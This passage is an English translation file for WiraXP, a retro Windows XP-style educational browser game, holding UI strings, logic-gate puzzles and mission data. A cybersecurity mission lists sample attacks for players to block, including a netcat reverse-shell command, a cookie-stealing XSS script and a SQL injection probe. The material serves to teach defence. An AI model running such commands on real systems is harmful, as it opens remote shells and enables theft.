import type { TranslationSchema } from './types';

export const en: TranslationSchema = {
	os: {
		start: 'Start',
		logOut: 'Log Out',
		settings: 'Settings',
		leaderboard: 'Leaderboard',
		lockPrompt: 'To begin, click your user account.',
		editProfile: 'Edit profile',
		createNewUser: 'Create New User',
		createNewUserHint: 'Click to enter your name',
		interactiveDesktop: 'Interactive Desktop Simulation',
		clickToLogOn: 'Click to log on',
		typeUsername: 'Type your username',
		shutdownMessage: 'It is now safe to turn off Wira One.',
		bootRestartBtn: 'Boot / Restart System',
		contextMenu: {
			refresh: 'Refresh',
			newEmptyWindow: 'New Empty Window',
			iconSize: 'Icon Size',
			small: 'Small',
			medium: 'Medium',
			large: 'Large',
			resetIcons: 'Reset Icons',
			closeAllWindows: 'Close All Windows'
		},
		toast: {
			saved: 'Session saved',
			desktopRefreshed: 'Desktop refreshed',
			storageReset: 'Storage reset'
		}
	},
	apps: {
		notepad: 'Untitled - Notepad',
		systemInfo: 'Welcome to WiraXP',
		codeTyper: 'CodeTyper.exe',
		conveyorAi: 'ConveyorAI.exe',
		settings: 'Settings',
		leaderboard: 'Scoreboard.exe - Hall of Fame',
		regexDetective: 'RegexDetective.exe',
		logicLab: 'LogicLab.exe',
		roadmapQuest: 'RoadmapQuest.exe',
		wiraTunes: 'WiraTunes.exe'
	},
	settings: {
		title: 'Settings',
		userNameLabel: 'User Name',
		userNameDesc: 'Change your display name on the Start Menu and Lock Screen.',
		applyBtn: 'Apply',
		savedFeedback: 'Saved',
		soundEffectsLabel: 'Sound Effects',
		soundEffectsDesc: 'Toggle application sound effects on or off.',
		windowAnimationsLabel: 'Window Animations',
		windowAnimationsDesc: 'Enable smooth open, close, and minimize window transitions.',
		languageLabel: 'Language',
		languageDesc: 'Choose your preferred display language.',
		english: 'English (en)',
		indonesian: 'Bahasa Indonesia (id)',
		autoSaveNotice: 'Preferences are saved automatically.'
	},
	welcome: {
		title: 'Welcome to WiraXP',
		bannerSubtitle: 'Interactive Retro Desktop Environment & Developer Arcade',
		tourTab: 'Tour',
		appsTab: 'Apps',
		specsTab: 'Specs',
		creditsTab: 'Credits',
		showOnStartup: 'Show Welcome screen on startup',
		feedbackBtn: 'Feedback & Suggestions',
		feedbackModalTitle: 'Feedback & Suggestions',
		feedbackModalDesc: 'Share your thoughts, suggestions, or report any bugs encountered in WiraXP.',
		nameLabel: 'Your Name',
		messageLabel: 'Message',
		sendBtn: 'Send Feedback',
		cancelBtn: 'Cancel',
		sending: 'Sending...',
		tourIntroTitle: 'Explore the WiraXP Luna Desktop Ecosystem',
		tourIntroBody: 'Welcome to an interactive retro Windows XP OS simulator. Solve logic puzzles, hone regex skills, achieve arcade scores, and enjoy computing nostalgia directly in the browser.',
		tourFeatures: [
			{
				badge: 'Developer Arcade',
				title: 'Gamified CS & Dev Playground',
				body: 'Train coding and computational science skills through 5 interactive labs: binary logic gates, regex forensics, skill tree roadmaps, typing speed, and AI data training.',
				actionLabel: 'Open Arcade Lab'
			},
			{
				badge: 'Cloud Leaderboard',
				title: 'Global Arcade Hall of Fame',
				body: 'Every puzzle score synchronizes automatically to the cloud database in real time. Compare your speed and efficiency with other players on Scoreboard.exe.',
				actionLabel: 'View Leaderboard'
			},
			{
				badge: 'Desktop Multitasking',
				title: 'Classic Windows XP Windowing',
				body: 'Drag titlebars, resize window edges, maximize dual windows, and minimize to the taskbar. All windows run independently inside your browser.',
				actionLabel: 'Explore Programs'
			},
			{
				badge: 'Auto-Save Engine',
				title: 'Seamless Browser Storage',
				body: 'Desktop icon arrangements, name preferences, themes, and score history are automatically saved in localStorage without requiring registration.',
				actionLabel: 'Open Settings'
			}
		],
		quickStartPrompt: 'Ready to crack your first digital vault puzzle?',
		playLogicLab: 'Play LogicLab.exe',
		totalInstalledApps: 'Total Installed Applications:',
		layout: 'Layout:',
		grid: 'Grid',
		list: 'List',
		launch: 'Launch',
		systemSpecsTitle: 'WiraXP Operating System',
		registeredTo: 'Registered to:',
		shellEngine: 'Shell Engine:',
		displayTheme: 'Display Theme:',
		storageBackend: 'Storage Backend:',
		openWindows: 'Open Windows:',
		active: 'active',
		openSettings: 'Open Settings',
		leaderboard: 'Leaderboard',
		createdBy: 'WiraXP created by:',
		editionLabel: 'Professional Edition',
		wldnzQuote: 'To all freshmen, students, and anyone just starting to learn computer science—hopefully WiraXP helps you grasp the fundamentals of informatics. Thank you!',
		pefiyeQuote: 'The purpose of WiraXP is to help people get the general idea of what programming is with fun and interactive programs.',
		cooldownDaily: (h: number) => `You have already sent feedback today. Please try again in ~${h} hour(s).`,
		cooldownWeekly: (d: number) => `Weekly limit reached (max 3 times per week). Please try again in ~${d} day(s).`,
		emptyMessageError: 'Please write your feedback or suggestions before sending.',
		feedbackSuccessTitle: 'Feedback Sent!',
		feedbackSuccessMsg: (name: string) => `Thank you, ${name}! Your feedback is invaluable to the development of WiraXP.`,
		feedbackErrorTitle: 'Transmission Blocked',
		feedbackSavedLocal: 'Your feedback has been saved on this device and will sync when reconnected.',
		feedbackNameLabel: 'Sender Name',
		feedbackMsgLabel: 'Feedback, Suggestions, or Feature Ideas',
		feedbackPlaceholder: 'Write your feedback here...',
		cancel: 'Cancel',
		send: 'Send',
		anonymous: 'Anonymous',
		welcomeTo: 'Welcome to',
		defaultTagline: 'Desktop application',
		versionInfo: 'Version 2026 (Build 2600.xpsp_client)',
		themeValue: 'Windows XP Luna (Blue)',
		storageValue: 'LocalStorage (`wira_one_save`) + Cloud Storage',
		techNote:
			'WiraXP is built on a modern web architecture (Svelte 5 Runes) blended with a touch of retro nostalgia. AI was used ethically as a research partner and coding assistant. All music streaming is played through official third-party API integrations.',
		closeBtn: 'Close',
		okBtn: 'OK',
		appSummaries: {
			'logic-lab': {
				tagline: 'Wire binary logic gates & crack 20 vault circuits.',
				badge: 'Solved'
			},
			'regex-detective': {
				tagline: 'Inspect forensic server logs using Regular Expressions.',
				badge: 'Cases'
			},
			'code-typer': {
				tagline: 'Test developer typing speed across 5 languages & Survival mode.',
				badge: 'XP'
			},
			'conveyor-ai': {
				tagline: 'Filter training data streams & defeat AI inference bosses.',
				badge: 'Bosses'
			},
			'roadmap-quest': {
				tagline: 'Web developer skill tree adventure across Frontend, Backend & DevOps.',
				badge: 'Stations'
			},
			leaderboard: {
				tagline: 'Hall of Fame arcade scores synced to global cloud database.',
				badge: 'Global Ranking'
			},
			'wira-tunes': {
				tagline: 'Retro MP3 audio synthesizer with nostalgic XP media player skin.',
				badge: 'Audio Player'
			},
			notepad: {
				tagline: 'Classic plain-text editor with F5 timestamps & .txt export.',
				badge: 'Utility'
			},
			settings: {
				tagline: 'Personalize your username, wallpaper, audio and system theme.',
				badge: 'Control Panel'
			}
		}
	},
	notepad: {
		untitled: 'Untitled - Notepad',
		fileMenu: 'File',
		newFile: 'New',
		saveAs: 'Save As...',
		exit: 'Exit',
		editMenu: 'Edit',
		selectAll: 'Select All',
		timeDate: 'Time/Date',
		clearAll: 'Clear All',
		formatMenu: 'Format',
		wordWrap: 'Word Wrap',
		charCount: (n: number) => `${n} ${n === 1 ? 'char' : 'chars'}`,
		cursorPos: (ln: number, col: number) => `Ln ${ln}, Col ${col}`
	},
	conveyorAi: {
		gameMenu: 'Game',
		resetProgress: 'Reset Progress...',
		confirmResetTitle: 'Reset all levels, scores & tutorial?',
		confirmBtn: 'Confirm',
		cancelBtn: 'Cancel',
		abortBtn: 'Abort',
		startMission: 'Start Mission',
		locked: 'Locked',
		unlocked: 'Unlocked',
		score: 'Score',
		accuracy: 'Accuracy',
		accuracyRate: 'Accuracy Rate',
		bestScore: 'Best Score',
		bestAccuracy: 'Best Accuracy',
		trainedAccuracy: 'Trained Accuracy',
		attacks: 'Attacks!',
		phaseSelectTitle: 'Select Mission',
		phaseSelectSubtitle: 'Choose an AI pipeline data sorting challenge',
		datasetCleanliness: 'Dataset Cleanliness',
		feedTheAi: 'Feed the AI Core',
		cleanTokensNeeded: 'Clean tokens needed before time runs out',
		dragTokensHint: 'Drag clean data tokens into the AI Core hopper. Let contaminated noise pass.',
		inferenceDefense: 't = 0s • Inference Defense Test',
		resultsTitle: 'Mission Debriefing',
		missionPassed: 'Mission Passed!',
		missionFailed: 'Mission Failed',
		playAgain: 'Play Again',
		nextMission: 'Next Mission',
		headerTitle: 'ConveyorAI',
		headerSubtitle: 'Train the AI with verified data and make sure fake data stays out',
		streak: 'Streak:',
		clearedBadge: 'CLEARED',
		lockedBadge: 'LOCKED',
		unlockRequirement: (lv: number) => `Beat Lv.${lv} to Unlock`,
		tutorialTitle: 'Tutorial:',
		tutorialText:
			'Let clean data flow into the AI Core — drag & drop (or tap) toxic data into Quarantine!',
		aiCore: 'AI Core',
		modelError: 'MODEL ERROR',
		pending: 'PENDING...',
		laser: 'LASER:',
		bossDefeatedTitle: (boss: string) => `${boss} Defeated!`,
		modelCrashTitle: (reason: string) => `Model Crash: ${reason}`,
		defenseSuccessDesc: 'Firewall lasers neutralized all 5 inference attacks.',
		defenseFailedDesc: (acc: number, threshold: number) => `Accuracy (${acc}%) fell below the ${threshold}% threshold.`,
		maxStreak: 'Max Streak:',
		correct: 'Correct:',
		mistakes: 'Mistakes:',
		bossBonus: 'Boss Bonus:',
		finalScore: 'Final Score:',
		nextBtn: 'Next',
		skipBtn: 'Skip',
		bossThresholdTitle: (threshold: number) => `${threshold}% Boss Threshold`,
		laneLabel: (lane: number) => `LANE ${lane}`,
		lanesSpeedLabel: (lanes: number, speed: string) => `${lanes} LANES • ${speed}x`,
		quarantineZone: 'Quarantine Discard (Drag Toxic Data Here)',
		dmgPopup: '-50 DMG!',
		purgedPopup: 'Purged!',
		goodLostPopup: '-50 Good Lost!',
		difficulty: {
			Standard: 'Standard',
			Elevated: 'Elevated',
			Critical: 'Critical'
		},
		failureReasons: {
			Overfitting: 'Overfitting',
			Underfitting: 'Underfitting'
		},
		missions: {
			'spam-detector': {
				name: 'Spam Detector AI',
				subtitle: 'Filter phishing & crypto scams out of legitimate inbox traffic.',
				bossName: 'PhishNet Overlord',
				cleanTokens: [
					{ label: 'Order Receipt', category: 'Transactional' },
					{ label: 'Team Standup', category: 'Internal' },
					{ label: 'Verified Invoice', category: 'Finance' },
					{ label: 'Flight Itinerary', category: 'Travel' },
					{ label: 'Password Reset', category: 'Auth' },
					{ label: 'Weekly Digest', category: 'Newsletter' }
				],
				toxicTokens: [
					{ label: 'Free Crypto!!!', category: 'Scam' },
					{ label: 'Claim $5000 Now', category: 'Phishing' },
					{ label: 'Urgent Wire Transfer', category: 'Fraud' },
					{ label: 'Hot Singles Nearby', category: 'Spam' },
					{ label: 'Click_Me_Win.exe', category: 'Malware' },
					{ label: 'Account Suspended!!', category: 'Spoof' }
				],
				bossPrompts: [
					{ prompt: 'Incoming: "Free Crypto!!! Send 1 ETH"', expectedAction: 'Quarantine Spam' },
					{ prompt: 'Incoming: "Verified Invoice #4092"', expectedAction: 'Deliver to Inbox' },
					{ prompt: 'Incoming: "Click_Me_Win.exe attached"', expectedAction: 'Block Payload' },
					{ prompt: 'Incoming: "Team Standup Notes"', expectedAction: 'Deliver to Inbox' },
					{ prompt: 'Incoming: "Urgent Wire Transfer"', expectedAction: 'Flag Phishing' }
				]
			},
			'cyber-guard': {
				name: 'Cybersecurity Guard AI',
				subtitle: 'Inspect live network packets and neutralize zero-day exploits.',
				bossName: 'Data Breach Boss',
				cleanTokens: [
					{ label: 'Verified SSL', category: 'TLS 1.3' },
					{ label: 'Clean Packet', category: 'TCP/443' },
					{ label: 'Signed JWT', category: 'Auth' },
					{ label: '2FA Handshake', category: 'MFA' },
					{ label: 'DNSSEC Valid', category: 'DNS' },
					{ label: 'Health Ping 200', category: 'HTTP' }
				],
				toxicTokens: [
					{ label: 'SQL Injection', category: 'Exploit' },
					{ label: 'XSS <script>', category: 'Injection' },
					{ label: 'SYN Flood', category: 'DDoS' },
					{ label: 'Reverse Shell', category: 'RCE' },
					{ label: 'MITM Spoof', category: 'Tamper' },
					{ label: 'Buffer Overflow', category: 'Memory' }
				],
				bossPrompts: [
					{ prompt: 'Probe: "SELECT * FROM users WHERE 1=1"', expectedAction: 'Drop SQLi' },
					{ prompt: 'Probe: "TLS 1.3 Verified SSL"', expectedAction: 'Allow Traffic' },
					{ prompt: 'Probe: "<script>stealCookies()</script>"', expectedAction: 'Sanitize XSS' },
					{ prompt: 'Probe: "Signed JWT + 2FA Handshake"', expectedAction: 'Grant Session' },
					{ prompt: 'Probe: "nc -e /bin/sh 10.0.0.9"', expectedAction: 'Sever Reverse Shell' }
				]
			},
			'medical-ai': {
				name: 'Medical Diagnosis AI',
				subtitle: 'Curate clinical diagnostics while purging corrupted & biased samples.',
				bossName: 'Artifact Drift Hydra',
				cleanTokens: [
					{ label: 'Calibrated MRI', category: 'Imaging' },
					{ label: 'Peer-Reviewed Lab', category: 'Pathology' },
					{ label: 'Vitals Telemetry', category: 'ECG' },
					{ label: 'Anonymized Chart', category: 'HIPAA' },
					{ label: 'Verified Biopsy', category: 'Oncology' },
					{ label: 'Control Cohort', category: 'Trial' }
				],
				toxicTokens: [
					{ label: 'Corrupted X-Ray', category: 'Artifact' },
					{ label: 'Biased Cohort', category: 'Skew' },
					{ label: 'Unlabeled Sample', category: 'Noise' },
					{ label: 'Sensor Drift +99', category: 'Fault' },
					{ label: 'Duplicate Record', category: 'Leakage' },
					{ label: 'Hallucinated Note', category: 'Corrupt' }
				],
				bossPrompts: [
					{ prompt: 'Scan: "Corrupted X-Ray (motion blur)"', expectedAction: 'Reject Sample' },
					{ prompt: 'Scan: "Calibrated MRI Slice #14"', expectedAction: 'Run Inference' },
					{ prompt: 'Scan: "Biased Cohort (n=3)"', expectedAction: 'Flag Dataset Skew' },
					{ prompt: 'Scan: "Verified Biopsy Marker"', expectedAction: 'Confirm Diagnosis' },
					{ prompt: 'Scan: "Sensor Drift +99°C"', expectedAction: 'Recalibrate Sensor' }
				]
			}
		}
	},
	codeTyper: {
		gameMenu: 'Game',
		resetProgress: 'Reset Progress...',
		confirmResetTitle: 'Reset all stats, XP & leaderboard?',
		confirmBtn: 'Confirm',
		cancelBtn: 'Cancel',
		language: 'Language',
		difficulty: 'Difficulty',
		mode: 'Mode',
		health: 'Health',
		time: 'Time',
		wpm: 'WPM',
		accuracy: 'Accuracy',
		typos: 'Typos',
		xp: 'XP',
		score: 'Score',
		startTypingHint: 'Click the code area and start typing. Typing begins on your first key. On Enter, leading spaces/tabs are auto-inserted.',
		postRunCard: 'Post-Run Educational Card',
		codeBreakdown: 'Code Breakdown',
		novice: 'Novice',
		intermediate: 'Intermediate',
		hardcore: 'Hardcore',
		sprint30s: '30s Sprint',
		sprint60s: '60s Sprint',
		survival: 'Survival',
		startBtn: 'Start',
		runningBtn: 'Running...',
		newRunBtn: 'New Run',
		leaderboardSubmit: 'Arcade Leaderboard submit:',
		namePlaceholder: 'Your name',
		submitBtn: 'Submit'
	},
	logicLab: {
		gameMenu: 'Game',
		resetProgress: 'Reset Progress...',
		confirmResetTitle: 'Reset all experiment progress and scores?',
		confirmBtn: 'Confirm',
		cancelBtn: 'Cancel',
		archiveTitle: 'Experiment Blueprint Archive',
		blueprintSubtitle: 'Select a binary logic circuit challenge to inspect, construct, and verify.',
		searchPlaceholder: 'Search experiment or code...',
		filterAll: 'All Levels',
		filterSolved: 'Solved',
		filterUnlocked: 'Available',
		taskPaneTitle: 'TASK PANE',
		technicianProfile: 'Lab Technician Profile',
		totalScore: 'Total Score',
		completed: 'Completed',
		currentLevel: 'Current Level',
		openExperiment: 'Open Experiment',
		solvedStatus: 'SOLVED',
		lockedStatus: 'LOCKED',
		toolboxTitle: 'Logic Gates Toolbox',
		componentLibrary: 'Component Library',
		missionBriefingTitle: 'Mission Briefing & Objectives',
		handbookTitle: 'Logic Gates 101 Handbook',
		handbookBtn: 'Logic Gates 101 Handbook',
		closeHandbook: 'Close Handbook',
		verifyBtn: 'Verify & Complete Circuit',
		backToArchive: 'Back to Archive',
		nextLevel: 'Next Experiment',
		retryLevel: 'Try Again',
		victoryTitle: 'Experiment Verified & Solved!',
		objectiveLabel: 'Mission Objective',
		targetSummaryLabel: 'Target Summary',
		truthTableLabel: 'Target Truth Table',
		liveOutput: 'LIVE OUTPUT',
		parWires: (count: number, par: number) => `Par: ${count}/${par} wires`,
		targetLabel: 'Target:',
		truthTable: 'TRUTH TABLE',
		feedback: {
			connectGate: 'Connect logic gates from the Toolbox to the Secret Vault Lock.',
			forbiddenGate: (gates: string) => `Mission rules forbid using ${gates} gate(s)!`,
			requiredGate: (gates: string) => `Make sure gate(s) ${gates} are connected to the Secret Vault Lock!`,
			truthTableMismatch: 'Truth table logic does not match. Re-check your gates & wiring!',
			adjustSwitches: 'Circuit is correct! Toggle switches so the output is 1 to unlock the vault.',
			circuitVerified: 'CIRCUIT VERIFIED! Output HIGH (1) reached & Secret Vault unlocked!'
		},
		componentsCount: (n: number) => `${n} components`,
		wiresCount: (n: number) => `${n} wires`,
		experiments: {
			1: {
				title: 'First Spark (AND Gate)',
				objective: 'Connect Switch A and Switch B to the AND gate, then draw 1 wire from the AND output to the Secret Vault Lock so it unlocks when both switches are ON (1).',
				hint: 'Connect Switch A & Switch B to the 2 input pins of the AND Gate, then connect 1 output pin of the AND Gate directly to the Secret Vault Lock. Make sure both switches are set to 1.'
			},
			2: {
				title: 'Emergency Route (OR Gate)',
				objective: 'Build an emergency alarm route using an OR gate so the Secret Vault opens if EITHER sensor (Switch A or Switch B) is active (1).',
				hint: 'Connect Switch A and Switch B to the OR Gate inputs, then draw 1 wire from the OR Gate output to the Secret Vault Lock. Turn on at least one switch.'
			},
			3: {
				title: 'The Signal Inverter (NOT Gate)',
				objective: 'Invert the alarm sensor signal (Switch B) using a NOT gate so the vault opens when the trigger sensor is 0.',
				hint: 'Switch A is a decoy input. Connect Switch B to the NOT Gate input, then the NOT Gate output to the Secret Vault Lock, and make sure Switch B is set to 0.'
			},
			4: {
				title: 'Dual Security Key (XOR Gate)',
				objective: 'Assemble an exclusive security key using an XOR gate so the vault opens ONLY if Switch A and Switch B have DIFFERENT states (1 and 0).',
				hint: 'Use the XOR Gate to compare Switch A and Switch B, then draw its output to the Secret Vault Lock.'
			},
			5: {
				title: 'Combo Lock Primer (XOR + AND)',
				objective: 'Combine XOR and AND gates: Switch A and B must be DIFFERENT (A ⊕ B), AND the Master Override Switch C must be active (1)!',
				hint: 'Connect Switch A & B to the XOR Gate (U1). Then connect the output of U1 and Switch C to the AND Gate (U2), and route it to the Secret Vault Lock!'
			},
			6: {
				title: 'The NAND Gate (Empty Board)',
				objective: 'The canvas is now empty! Take a NAND gate from the Toolbox on the left and wire it so the vault locks (0) ONLY if Switch A and B are both 1.',
				hint: 'Click or drag a [NAND Gate] from the Component Toolbox on the left, connect Switch A & B to the NAND inputs, then wire the NAND output to the Secret Vault Lock.'
			},
			7: {
				title: 'The NOR Gate (Zero-State Lock)',
				objective: 'Take a NOR gate from the Toolbox and wire it so the vault opens (1) ONLY when both switches (Switch A and Switch B) are OFF (0).',
				hint: 'Drag a [NOR Gate] onto the circuit board, connect Switch A and Switch B to the NOR inputs, and make sure both switches are set to 0.'
			},
			8: {
				title: '3-Way Security Interlock',
				objective: 'The vault requires authorization from 3 keys simultaneously! Cascade two AND gates so the vault opens only if Switch A, B, and C are all ON (1).',
				hint: 'Take 2 [AND Gate]s. Combine Switch A & B into the first AND gate, then combine the first AND output with Switch C into the second AND gate.'
			},
			9: {
				title: 'The Equality Key (XNOR Gate)',
				objective: 'Use an XNOR gate to detect signal equality: the vault opens (1) whenever Switch A and Switch B have the SAME value (0-0 or 1-1).',
				hint: 'Take an [XNOR Gate] from the Toolbox, connect Switch A & B to its inputs, then route the XNOR output to the Secret Vault Lock.'
			},
			10: {
				title: 'Override Protocol',
				objective: 'The Primary Key (Switch A) must be active (1), accompanied by at least one of the backup keys (Switch B or Switch C).',
				hint: 'Use an [OR Gate] to combine Switch B and C first, then combine that OR output with Switch A using an [AND Gate].'
			},
			11: {
				title: 'De Morgan',
				objective: 'Build logic identical to a NAND gate (¬(A · B)) WITHOUT using a NAND gate! Use De Morgan’s Law: invert A and B with NOT, then combine them with OR.',
				hint: 'Take 2 [NOT Gate]s to invert Switch A and Switch B, then feed both inverted results into 1 [OR Gate]!'
			},
			12: {
				title: 'Majority Vote System',
				objective: 'The security council vault opens if a MAJORITY (at least 2 out of 3) of switches A, B, and C are set to ON (1).',
				hint: 'Check three pairs with 3 AND gates: (A AND B), (B AND C), and (A AND C). Then combine all three using 2 OR gates!'
			},
			13: {
				title: 'Odd Parity Checker',
				objective: 'Assemble an odd parity detector: the vault opens ONLY if an ODD number of switches are ON (1) (either 1 switch or 3 switches).',
				hint: 'Cascade 2 [XOR Gate]s: connect A & B to the first XOR, then connect its output and C to the second XOR.'
			},
			14: {
				title: 'The Implication Rule (A → B)',
				objective: 'Apply the logical implication rule "IF A is active (1), THEN B must be active (1)". The vault locks (0) only if A=1 but B=0.',
				hint: 'Invert Switch A using a [NOT Gate], then combine the result with Switch B using an [OR Gate].'
			},
			15: {
				title: 'MID-BOSS: 2-to-1 Data Selector',
				objective: 'Build a Multiplexer (MUX) circuit! Switch C acts as path selector: if C=0 the Vault follows Switch A; if C=1 the Vault follows Switch B.',
				hint: 'Path 1: connect Switch A and [NOT Switch C] to [AND Gate 1]. Path 2: connect Switch B and Switch C to [AND Gate 2]. Combine both AND outputs into an [OR Gate]!'
			},
			16: {
				title: '4-Way Sector Access',
				objective: 'The vault opens if North Sector (Switch A & B) are both active, OR South Sector (Switch C & D) are both active.',
				hint: 'Use 2 [AND Gate]s for pairs (A,B) and (C,D), then combine both outputs with 1 [OR Gate].'
			},
			17: {
				title: 'The Traitor Switch',
				objective: 'All three agents (Switch A, B, and C) must be active (1), BUT Switch D (sabotage) must remain in the off state (0)!',
				hint: 'Invert Switch D with a [NOT Gate], then combine A, B, C, and the NOT D result using 3 cascaded [AND] gates.'
			},
			18: {
				title: 'Even Parity Lock (4-Bit)',
				objective: '4-bit even parity lock: the vault opens (1) when an EVEN number of switches (0, 2, or 4) are ON among A, B, C, D.',
				hint: 'Cascade 3 [XNOR] gates: XNOR(A, B), then XNOR with C, then XNOR with D (or cascaded XORs ending with NOT/XNOR).'
			},
			19: {
				title: 'The Magnitude Comparator (A > B)',
				objective: 'Build a 1-bit binary comparator: the vault opens ONLY if the value of Switch A is greater than Switch B (A = 1 and B = 0).',
				hint: 'Invert Switch B using a [NOT Gate], then combine Switch A and the inverted B using an [AND Gate].'
			},
			20: {
				title: 'FINAL BOSS: Master Egg Cipher',
				objective: 'Final exam for Chief Architect! Crack the Master Egg Cipher requiring: pair (A ≠ B) AND pair (C ≠ D) AND Master Key E must be active (1)!',
				hint: '1) Connect A & B to [XOR 1]. 2) Connect C & D to [XOR 2]. 3) Combine both XOR outputs with [AND 1]. 4) Combine that result with Switch E using [AND 2] to the Master Vault!'
			}
		},
		showTaskPane: 'Show Task Pane',
		hideTaskPane: 'Hide Task Pane',
		showTasks: 'Show Tasks',
		hideTasks: 'Hide Tasks',
		openTaskPaneTitle: 'Open Task Pane',
		addressLabel: 'Address',
		searchEnginePlaceholder: 'Search experiments / gates (NAND, MUX)...',
		circuitArchiveHeader: 'Circuit Experiment Archive (20 Missions)',
		showingBlueprints: (filtered: number, total: number) => `Showing ${filtered} of ${total} circuit blueprints.`,
		filterSemua: 'All',
		filterTerbuka: 'Unlocked',
		filterSelesai: 'Solved',
		noExperimentsFound: (query: string) => `No experiments match your search "${query}".`,
		resetSearchFilter: 'Reset Search Filter',
		badgeSolved: (score: number) => `[ SOLVED - ${score.toLocaleString()} pts ]`,
		badgeReady: '[ READY TO BUILD ]',
		badgeLocked: (prevId: number) => `[ LOCKED - Complete Exp ${prevId} ]`,
		replayLab: 'Replay Lab',
		openCircuitLab: 'Open Circuit Lab',
		labTechnicianProfile: 'Lab Technician Profile',
		technicianOnDuty: 'Technician on Duty:',
		totalLogicScore: 'Total Logic Score:',
		circuitsSolved: 'Circuits Solved:',
		percentComplete: (pct: number) => `${pct}% complete`,
		quickLinksTitle: 'Quick Links & Lab Tools',
		launchSandbox: 'Launch Sandbox',
		gatesHandbook: 'Gates 101 Handbook',
		minimizeSection: 'Minimize section',
		expandSection: 'Expand section',
		levelBadge: (lvl: string | number) => `LEVEL ${lvl}`,
		progressInfoTitle: 'Progress Info:',
		progressInfoBody: 'Lv 1–5: Guided Lab • Lv 6–20: Empty Board • Lv 15 & 20: Boss Stages.',
		toolbar: {
			archive: 'Archive',
			puzzleMode: 'Puzzle Mode',
			freeplaySandbox: 'Freeplay Sandbox',
			run: 'RUN',
			pause: 'PAUSE',
			resetWires: 'RESET WIRES',
			clear: 'Clear',
			voltageLabel: 'Voltage:',
			voltageActive: '5.0V ACTIVE',
			voltageStandby: '5.0V STANDBY',
			handbookTooltip: 'Open Logic Gates 101 Handbook'
		},
		menu: {
			file: 'File',
			newSandbox: 'New Sandbox Circuit',
			openArchive: 'Open Experiment Archive...',
			exitDesktop: 'Exit to WiraXP Desktop',
			edit: 'Edit',
			resetWires: 'Reset All Wires',
			resetBoard: 'Reset Board Layout',
			circuit: 'Circuit',
			puzzleExperiments: (count: number) => `Puzzle Experiments (${count})`,
			freeplaySandbox: 'Freeplay Sandbox Lab',
			simulation: 'Simulation',
			runSim: 'Run Simulation',
			pauseSim: 'Pause Simulation',
			help: 'Help',
			handbook: 'Logic Gates 101 Handbook'
		},
		toolbox: {
			sandboxBadge: '∞ FREE',
			gatesBadge: '7 GATES',
			collapseTitle: 'Collapse Toolbox',
			expandTitle: 'Expand Component Toolbox',
			collapsedLabel: 'TOOLBOX',
			mobileExpandLabel: '+ Add Logic Gates (Toolbox)',
			expandBtn: '▼ Expand',
			searchPlaceholder: 'Search components...',
			categories: {
				inputsTiming: 'INPUTS & TIMING',
				logicGates: 'LOGIC GATES',
				outputsSecurity: 'OUTPUTS & SECURITY'
			},
			items: {
				SWITCH: 'Toggle Switch (0/1)',
				CLOCK: 'Clock Pulse (1Hz)',
				AND: 'AND Gate',
				OR: 'OR Gate',
				NOT: 'NOT Gate',
				XOR: 'XOR Gate',
				NAND: 'NAND Gate',
				NOR: 'NOR Gate',
				XNOR: 'XNOR Gate',
				BULB: 'Indicator Bulb',
				VAULT: 'Secret Vault Lock',
				DISPLAY_4BIT: '4-Bit Output Display'
			},
			hintClick: 'Click',
			hintOr: 'or',
			hintDrag: 'Drag',
			hintSuffix: 'logic gates onto the center circuit board.'
		},
		handbook: {
			modalTitle: 'Logic Gates 101 Handbook — WiraLab Reference',
			wiringTitle: 'How to Connect Wires:',
			wiringInstructions: 'Click an Output pin circle (on the right side of a switch/gate), then click an Input pin circle (on the left side of a gate/bulb/vault). Click any wire at any time to disconnect it.',
			gates: {
				AND: {
					name: 'AND Gate',
					summary: 'Outputs 1 only when BOTH inputs are 1.'
				},
				OR: {
					name: 'OR Gate',
					summary: 'Outputs 1 when at least one input is 1.'
				},
				NOT: {
					name: 'NOT Gate (Inverter)',
					summary: 'Inverts a binary signal from 0 to 1 or vice versa.'
				},
				XOR: {
					name: 'XOR Gate (Exclusive OR)',
					summary: 'Outputs 1 only when both inputs have different values.'
				},
				NAND: {
					name: 'NAND Gate',
					summary: 'Inverse of AND: outputs 0 only when both inputs are 1.'
				},
				NOR: {
					name: 'NOR Gate',
					summary: 'Inverse of OR: outputs 1 only when both inputs are 0.'
				},
				XNOR: {
					name: 'XNOR Gate',
					summary: 'Outputs 1 when both inputs have the SAME value (0-0 or 1-1).'
				}
			}
		},
		smartTips: [
			'Tip 1/9 (AND Gate): Output turns ON (1) ONLY if ALL inputs are 1.',
			'Tip 2/9 (OR Gate): Output turns ON (1) if EITHER or both inputs are 1.',
			'Tip 3/9 (NOT Gate): Signal inverter! Flips 1 to 0, and 0 to 1.',
			'Tip 4/9 (XOR Gate): Output turns ON (1) ONLY if both inputs are DIFFERENT (1 and 0).',
			'Tip 5/9 (Duplicate Shortcut): Click a gate on the board and press Ctrl+D to duplicate quickly!',
			'Tip 6/9 (Copy, Cut & Paste): Use Ctrl+C, Ctrl+X, and Ctrl+V to copy or move gates.',
			'Tip 7/9 (Delete Component): Select a gate and press Delete or Backspace to remove it.',
			'Tip 8/9 (Zoom & Pan Canvas): Use Ctrl + Scroll Wheel to zoom, and drag empty space to pan the board.',
			'Tip 9/9 (Cut Wires & Empty Board): Click any wire to disconnect it. Starting Level 6, drag gates from the left Toolbox!'
		],
		smartTipsPrevTitle: 'Previous Tip',
		smartTipsNextTitle: 'Next Tip',
		mission: {
			collapseTitle: 'Collapse Mission Briefing',
			expandTitle: 'Expand Mission Briefing',
			collapsedLabel: 'MISSION',
			mobileTitle: 'Mission Briefing',
			expandBtn: '▲ Expand',
			gateSuffix: 'GATE',
			liveCheck: 'Live Check',
			checklistGatePath: (gates: string) => `${gates} gate(s) connected in path`,
			checklistTruthTable: 'All Truth Table logic verified',
			checklistVaultUnlocked: 'Indicator Bulb & Secret Vault open (1)',
			hideHint: 'Hide Hint',
			showHint: 'Show Circuit Hint',
			verifyCompleteBtn: 'VERIFY & COMPLETE LEVEL',
			wireToUnlockBtn: 'Wire Circuit to Unlock',
			addGatesBtn: '+ Add Gates',
			verifyShortBtn: 'Verify & Complete',
			vaultLockedBtn: 'Vault Locked'
		},
		canvas: {
			sandboxBreadboard: 'Sandbox Breadboard',
			circuitBreadboard: 'Circuit Breadboard',
			pendingWireHint: 'Click target INPUT pin (ESC to cancel)',
			liveStatus: 'LIVE',
			pausedStatus: 'PAUSED',
			zoomTitle: 'Zoom In / Out (or use Ctrl + Scroll)',
			zoomOutTitle: 'Zoom Out (-)',
			zoomResetTitle: 'Reset Zoom to 100%',
